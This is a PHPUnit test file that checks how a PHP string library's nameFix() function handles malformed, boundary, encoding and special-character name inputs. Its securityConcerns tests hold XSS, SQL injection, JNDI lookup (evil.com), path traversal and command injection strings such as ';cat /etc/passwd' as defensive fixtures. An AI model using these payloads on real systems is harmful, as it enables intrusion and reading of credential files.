<?php

declare(strict_types=1);

namespace MarjovanLier\StringManipulation\Tests\Unit;

use MarjovanLier\StringManipulation\StringManipulation;
use PHPUnit\Framework\Attributes\CoversClass;
use PHPUnit\Framework\Attributes\TestWith;
use PHPUnit\Framework\Exception;
use PHPUnit\Framework\ExpectationFailedException;
use PHPUnit\Framework\TestCase;
use PHPUnit\Framework\Attributes\Test;

/**
 * Negative flow tests for StringManipulation::nameFix() with malformed and hostile inputs.
 *
 * Covers malformed inputs, boundary conditions, security concerns and error scenarios.
 * Inputs that need a function call to build live in NameFixNegativeFlowStressTest.
 *
 * @internal
 */
#[CoversClass(StringManipulation::class)]
final class NameFixNegativeFlowTest extends TestCase
{
    /**
     * Test malformed and invalid input patterns.
     *
     * @throws ExpectationFailedException
     */
    // Only punctuation
    #[Test]
    #[TestWith(['...', ' '])] // removeAccents converts dots to spaces, then trim
    #[TestWith(['!!!', '!!!'])]
    #[TestWith(['???', ' '])]
    #[TestWith(['---', '---'])]
    #[TestWith(['___', '___'])]
    // Mixed invalid patterns
    #[TestWith(['.name.', ' Name '])]
    #[TestWith(['-name-', '-Name-'])]
    #[TestWith(['_name_', '_name_'])]
    #[TestWith(['name...', 'Name '])]
    #[TestWith(['name!!!', 'Name!!!'])]
    // Invalid prefix combinations
    #[TestWith(['macmac', 'MacMac'])]
    #[TestWith(['mcmc', 'McMc'])]
    #[TestWith(['vanvan', 'Vanvan'])]
    #[TestWith(['dede', 'Dede'])]
    // Malformed hyphenated names
    #[TestWith(['-smith', '-Smith'])]
    #[TestWith(['smith-', 'Smith-'])]
    #[TestWith(['--smith--', '--Smith--'])]
    #[TestWith(['smith--jones', 'Smith--Jones'])]
    // Malformed apostrophes
    #[TestWith(["'start", "'start"])]
    #[TestWith(["end'", "End'"])]
    #[TestWith(["mi'ddle", "Mi'ddle"])]
    #[TestWith(["''double''", "''double''"])]
    // Nonsensical combinations
    #[TestWith(["mc-van-de-la-o'brien", "Mc-van-de-la-O'brien"])]
    #[TestWith(["macvanderlao'sullivan", "MacVanderlao'sullivan"])]
    public static function malformedInputs(string $input, string $expected): void
    {
        self::assertSame($expected, StringManipulation::nameFix($input));
    }

    /**
     * Test boundary conditions and limits.
     *
     * @throws ExpectationFailedException
     */
    // Single character edge cases (use string literals only)
    #[Test]
    #[TestWith(['a', 'A'])]
    #[TestWith(['z', 'Z'])]
    #[TestWith(['A', 'A'])]
    #[TestWith(['Z', 'Z'])]
    #[TestWith([' ', ''])]
    // Two character combinations
    #[TestWith(['mc', 'Mc'])]
    #[TestWith(['ma', 'Ma'])] // Not 'mac'
    #[TestWith(['ab', 'Ab'])]
    #[TestWith(['zz', 'Zz'])]
    // Minimum prefix lengths
    #[TestWith(['van', 'van'])] // Single word, van prefix rule applies
    #[TestWith(['von', 'von'])]
    #[TestWith(['mac', 'Mac'])]
    #[TestWith(['mcd', 'McD'])] // Current implementation triggers Mc
    public static function boundaryConditions(string $input, string $expected): void
    {
        self::assertSame($expected, StringManipulation::nameFix($input));
    }

    /**
     * Test inputs that could cause security issues.
     *
     * @throws ExpectationFailedException
     */
    // Potential injection patterns (should be harmless, no automatic capitalisation)
    #[Test]
    #[TestWith(['<script>alert("xss")</script>', '<script>alert("xss")</script>'])]
    #[TestWith(['DROP TABLE users;', 'Drop Table Users;'])] // Spaces create word boundaries
    #[TestWith(['${jndi:ldap://evil.com}', '${jndi:ldap://evil Com}'])]
    // SQL injection attempts
    #[TestWith(["'; DROP TABLE names; --", "'; Drop Table Names; --"])]
    #[TestWith(["admin'--", "Admin'--"])]
    #[TestWith(["1' OR '1'='1", "1' Or '1'='1"])]
    // Path traversal attempts
    #[TestWith(['../../../etc/passwd', ' / / /etc/passwd'])]
    #[TestWith(['..\\..\\windows\\system32', ' \ \windows\system32'])]
    // Command injection attempts
    #[TestWith(['`whoami`', '`whoami`'])]
    #[TestWith(['$(whoami)', '$(whoami)'])]
    #[TestWith([';cat /etc/passwd', ';cat /etc/passwd'])]
    // Format string attacks
    #[TestWith(['%s%s%s%s', '%s%s%s%s'])]
    #[TestWith(['%n%n%n%n', '%n%n%n%n'])]
    // Unicode exploitation attempts
    #[TestWith(['\\u202eadmin', '\\u202eadmin'])] // Right-to-left override
    #[TestWith(["test\u0000admin", 'Test\u0000admin'])] // Null byte
    public static function securityConcerns(string $input, string $expected): void
    {
        self::assertSame($expected, StringManipulation::nameFix($input));
    }

    /**
     * Test invalid character encodings and corruption.
     *
     * Only the string return type is asserted: the exact output is not
     * pinned due to encoding handling complexity.
     *
     * @throws Exception
     * @throws ExpectationFailedException
     */
    // Invalid UTF-8 sequences (will be handled by utf8Ansi)
    #[Test]
    #[TestWith(["\xFF\xFE"])] // BOM characters
    #[TestWith(["\xC0\x80"])] // Overlong encoding
    #[TestWith(["\xED\xA0\x80"])] // Surrogate characters
    // Mixed encodings
    #[TestWith(["café\xFF\xFErestaurant"])]
    // Control characters
    #[TestWith(["name\x00hidden"])]
    #[TestWith(["name\x1Fcontrol"])]
    #[TestWith(["name\x7Fdelete"])]
    // Backspace and form feed
    #[TestWith(["name\x08\x0C"])]
    // Line separators
    #[TestWith(["name\x0B\x0C\x0D\x0A"])]
    public static function invalidEncodings(string $input): void
    {
        self::assertIsString(StringManipulation::nameFix($input));
    }

    /**
     * Test numeric edge cases and mixed alphanumeric.
     *
     * @throws ExpectationFailedException
     */
    // Leading numbers (ucwords doesn't capitalise after numbers)
    #[Test]
    #[TestWith(['123smith', '123smith'])]
    #[TestWith(['456-jones', '456-Jones'])] // Hyphen creates word boundary
    #[TestWith(['789macarthur', '789MacArthur'])] // A digit before the prefix does not block it
    // Numbers in middle
    #[TestWith(['smith123jones', 'Smith123jones'])]
    #[TestWith(['mac123donald', 'Mac123donald'])]
    // Only numbers (as strings)
    #[TestWith(['0', '0'])]
    #[TestWith(['000', '000'])]
    #[TestWith(['123456789', '123456789'])]
    // Negative numbers (hyphen creates word boundary)
    #[TestWith(['-123', '-123'])]
    #[TestWith(['-456smith', '-456smith'])]
    // Decimal numbers (dots become spaces)
    #[TestWith(['3.14smith', '3 14smith'])]
    #[TestWith(['pi3.14159', 'Pi3 14159'])]
    // Scientific notation (dots become spaces)
    #[TestWith(['1e10', '1e10'])]
    #[TestWith(['2.5e-3smith', '2 5e-3smith'])]
    // Hexadecimal patterns (no automatic capitalisation without word boundaries)
    #[TestWith(['0x1234', '0x1234'])]
    #[TestWith(['deadbeef', 'Deadbeef'])]
    // Binary patterns
    #[TestWith(['0b1010', '0b1010'])]
    #[TestWith(['10101010', '10101010'])]
    public static function numericEdgeCases(string $input, string $expected): void
    {
        self::assertSame($expected, StringManipulation::nameFix($input));
    }

    /**
     * Test extreme whitespace scenarios.
     *
     * @throws ExpectationFailedException
     */
    // Only whitespace (trim removes leading/trailing spaces)
    #[Test]
    #[TestWith([' ', ''])]
    #[TestWith(['  ', ''])]
    #[TestWith(["\t", ''])]
    #[TestWith(["\n", ''])]
    #[TestWith(["\r\n", ''])]
    // Mixed whitespace
    #[TestWith([" \t\n\r ", ''])]
    #[TestWith([" \x0B\x0C ", "\x0c"])] // Vertical tab, form feed
    // Non-breaking spaces
    #[TestWith(["\xC2\xA0", "\xC2\xA0"])] // Non-breaking space
    #[TestWith(["name\xC2\xA0test", "Name\xC2\xA0test"])]
    // Zero-width characters
    #[TestWith(["name\xE2\x80\x8Btest", "Name\xE2\x80\x8Btest"])] // Zero-width space
    #[TestWith(["name\xEF\xBB\xBFtest", "Name\xEF\xBB\xBFtest"])] // Zero-width no-break space
    // Tab variations
    #[TestWith(["name\ttest", "Name\tTest"])]
    #[TestWith(["name\x0Btest", "Name\x0BTest"])] // Vertical tab
    // Mixed line endings
    #[TestWith(["name\r\ntest", "Name\r\nTest"])]
    #[TestWith(["name\n\rtest", "Name\n\rTest"])]
    public static function extremeWhitespace(string $input, string $expected): void
    {
        self::assertSame($expected, StringManipulation::nameFix($input));
    }

    /**
     * Test special character edge cases.
     *
     * @throws ExpectationFailedException
     */
    // Currency symbols (no word boundary for most symbols)
    #[Test]
    #[TestWith(['£smith', '£smith'])]
    #[TestWith(['jones$', 'Jones$'])]
    #[TestWith(['name€test', 'Name€test'])]
    #[TestWith(['¥en', '¥en'])]
    // Mathematical symbols (some create word boundaries)
    #[TestWith(['name±test', 'Name±test'])]
    #[TestWith(['x²+y²', 'X²+y²'])]
    #[TestWith(['∑smith', '∑smith'])]
    #[TestWith(['∞name', '∞name'])]
    // Punctuation extremes
    #[TestWith(['!!!!!name!!!!!', '!!!!!name!!!!!'])]
    #[TestWith(['?????test?????', ' Test '])]
    #[TestWith(['.....dot.....', ' Dot '])]
    // Brackets and braces
    #[TestWith(['(name)', '(name)'])]
    #[TestWith(['[test]', '[test]'])]
    #[TestWith(['{value}', '{value}'])]
    #[TestWith(['<angle>', '<angle>'])]
    // Quotation marks
    #[TestWith(['"quoted"', '"quoted"'])]
    #[TestWith(["'single'", "'single'"])]
    #[TestWith(['`backtick`', '`backtick`'])]
    // Symbols that create word boundaries
    #[TestWith(['name@domain', 'Name@domain'])]
    #[TestWith(['test#hash', 'Test#hash'])]
    #[TestWith(['user%percent', 'User%percent'])]
    #[TestWith(['key=value', 'Key=value'])]
    // Invisible characters
    #[TestWith(['name\\u200Ctest', 'Name\\u200ctest'])] // Zero-width non-joiner
    #[TestWith(['name\\u200Dtest', 'Name\\u200dtest'])] // Zero-width joiner
    public static function specialCharacterEdgeCases(string $input, string $expected): void
    {
        self::assertSame($expected, StringManipulation::nameFix($input));
    }

    /**
     * Test concatenation and composition edge cases.
     *
     * @throws ExpectationFailedException
     */
    // Empty components
    #[Test]
    #[TestWith(['name-', 'Name-'])]
    #[TestWith(['-name', '-Name'])]
    #[TestWith(['name--', 'Name--'])]
    #[TestWith(['--name', '--Name'])]
    // Prefix confusion
    #[TestWith(['macbeth', 'MacBeth'])] // Should trigger Mac prefix
    #[TestWith(['machine', 'MacHine'])] // Current implementation triggers Mac prefix
    #[TestWith(['mcdoogle', 'McDoogle'])] // Should trigger Mc prefix
    #[TestWith(["mcdonald's", "McDonald's"])] // Possessive
    // Multiple apostrophes
    #[TestWith(["o'brien's", "O'brien's"])]
    #[TestWith(["d'artagnan's", "D'artagnan's"])]
    #[TestWith(["can't", "Can't"])]
    #[TestWith(["won't", "Won't"])]
    // Mixed language patterns
    #[TestWith(["josé-o'brien-van der waals", "Jose-O'brien-van der Waals"])]
    #[TestWith(['müller-macdonald-de la cruz', 'Muller-MacDonald-de la Cruz'])]
    // Extreme combinations
    #[TestWith(['van der van der van der van der smith', 'van der van der van der van der Smith'])]
    #[TestWith(["mac-mc-o'brien-de la-von-bin-al", "Mac-Mc-O'brien-de la-von-Bin-Al"])]
    public static function compositionEdgeCases(string $input, string $expected): void
    {
        self::assertSame($expected, StringManipulation::nameFix($input));
    }
}
